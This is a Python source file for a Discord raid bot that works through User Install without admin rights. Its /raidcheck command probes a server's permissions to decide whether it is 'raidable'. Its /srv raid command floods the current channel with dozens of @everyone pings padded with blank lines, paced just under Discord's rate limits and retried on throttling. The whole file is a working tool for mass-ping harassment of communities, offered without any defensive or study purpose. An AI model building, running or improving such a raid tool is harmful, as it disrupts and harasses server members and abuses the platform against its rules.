# language: Python, file: raid_bot.py
# Raid checker + /srv raid — works via User Install (no admin/server install needed).
# Run: DISCORD_TOKEN="YOUR_TOKEN" python3 raid_bot.py

import asyncio
import os
import random
import sys
import time

import discord
from discord import app_commands

TOKEN = os.environ.get("DISCORD_TOKEN", "")
if not TOKEN:
    print("[raid] DISCORD_TOKEN not set.")
    sys.exit(1)

intents = discord.Intents.default()
intents.guilds = True
intents.members = True
intents.message_content = True

client = discord.Client(intents=intents)
tree = app_commands.CommandTree(client)

PING_MSG = "@everyone\n" + ("\n" * 100)
USER_INSTALL_SPAM = 60

_gate_lock = asyncio.Lock()
_last_request = 0.0
GLOBAL_RATE = 28.0
_min_interval = 1.0 / GLOBAL_RATE
bg_tasks = []


async def gate():
    global _last_request
    async with _gate_lock:
        now = time.monotonic()
        wait = _min_interval - (now - _last_request)
        if wait > 0:
            await asyncio.sleep(wait)
        _last_request = time.monotonic()


async def safe_send(ch, content):
    for _ in range(3):
        await gate()
        try:
            await ch.send(
                content,
                allowed_mentions=discord.AllowedMentions(everyone=True, users=True, roles=True),
            )
            return True
        except discord.HTTPException as e:
            if e.status == 429:
                await asyncio.sleep(getattr(e, "retry_after", 0.3))
                continue
            return False
        except Exception:
            return False
    return False


async def spam_channel(ch, count):
    for _ in range(count):
        ok = await safe_send(ch, PING_MSG)
        if not ok:
            break
        await asyncio.sleep(random.uniform(0.15, 0.35))


def is_raidable(interaction: discord.Interaction) -> tuple[bool, str]:
    guild = interaction.guild
    if guild is None:
        return False, "not in a server"

    app_perms = getattr(interaction, "app_permissions", None)
    if app_perms:
        if app_perms.administrator:
            return True, "bot has Administrator"
        if app_perms.manage_channels and app_perms.manage_roles:
            return True, "bot has Manage Channels + Manage Roles"

    me = guild.me
    if me is not None:
        p = me.guild_permissions
        if p.administrator:
            return True, "bot has Administrator (cached)"
        if p.manage_channels and p.manage_roles:
            return True, "bot has Manage Channels + Manage Roles (cached)"

    ch = interaction.channel
    if isinstance(ch, discord.TextChannel):
        try:
            ow = ch.overwrites_for(guild.default_role)
            if ow.use_application_commands is not False:
                return True, "channel allows app commands / external apps (user install)"
        except Exception:
            pass

    try:
        ev = guild.default_role.permissions
        if ev.use_application_commands:
            return True, "@everyone can use application commands (user install)"
    except Exception:
        pass

    return False, "no perms and channel blocks external apps"


@tree.command(name="raidcheck", description="Check if this server is raidable")
@app_commands.allowed_installs(guilds=True, users=True)
@app_commands.allowed_contexts(guilds=True, dms=True, private_channels=True)
async def raidcheck_cmd(interaction: discord.Interaction):
    raidable, reason = is_raidable(interaction)
    if raidable:
        embed = discord.Embed(
            description=f"# ✅ The server is raidable!\n-# {reason}",
            color=0x2ECC71,
        )
    else:
        embed = discord.Embed(
            description="# ❌ The server is not raidable!\n-# This means you cant raid this server.",
            color=0xFF0000,
        )
    await interaction.response.send_message(embed=embed, ephemeral=True)


@tree.command(name="srv", description="Server raid command")
@app_commands.describe(action="raid")
@app_commands.choices(action=[app_commands.Choice(name="raid", value="raid")])
@app_commands.allowed_installs(guilds=True, users=True)
@app_commands.allowed_contexts(guilds=True, dms=True, private_channels=True)
async def srv_cmd(interaction: discord.Interaction, action: app_commands.Choice[str]):
    if action.value != "raid":
        return

    raidable, reason = is_raidable(interaction)
    if not raidable:
        embed = discord.Embed(
            description=f"# ❌ The server is not raidable!\n-# {reason}",
            color=0xFF0000,
        )
        await interaction.response.send_message(embed=embed, ephemeral=True)
        return

    await interaction.response.defer(ephemeral=True)
    ch = interaction.channel
    if ch is not None:
        bg_tasks.append(asyncio.create_task(spam_channel(ch, USER_INSTALL_SPAM)))
    try:
        await interaction.followup.send("✅ raid started", ephemeral=True)
    except Exception:
        pass


@client.event
async def setup_hook():
    try:
        synced = await tree.sync()
        print(f"[raid] global sync: {len(synced)} command(s)")
    except Exception as e:
        print(f"[raid] sync failed: {e}")


@client.event
async def on_ready():
    print(f"[raid] READY {client.user} ({client.user.id}) · guilds: {len(client.guilds)}")


if __name__ == "__main__":
    client.run(TOKEN)
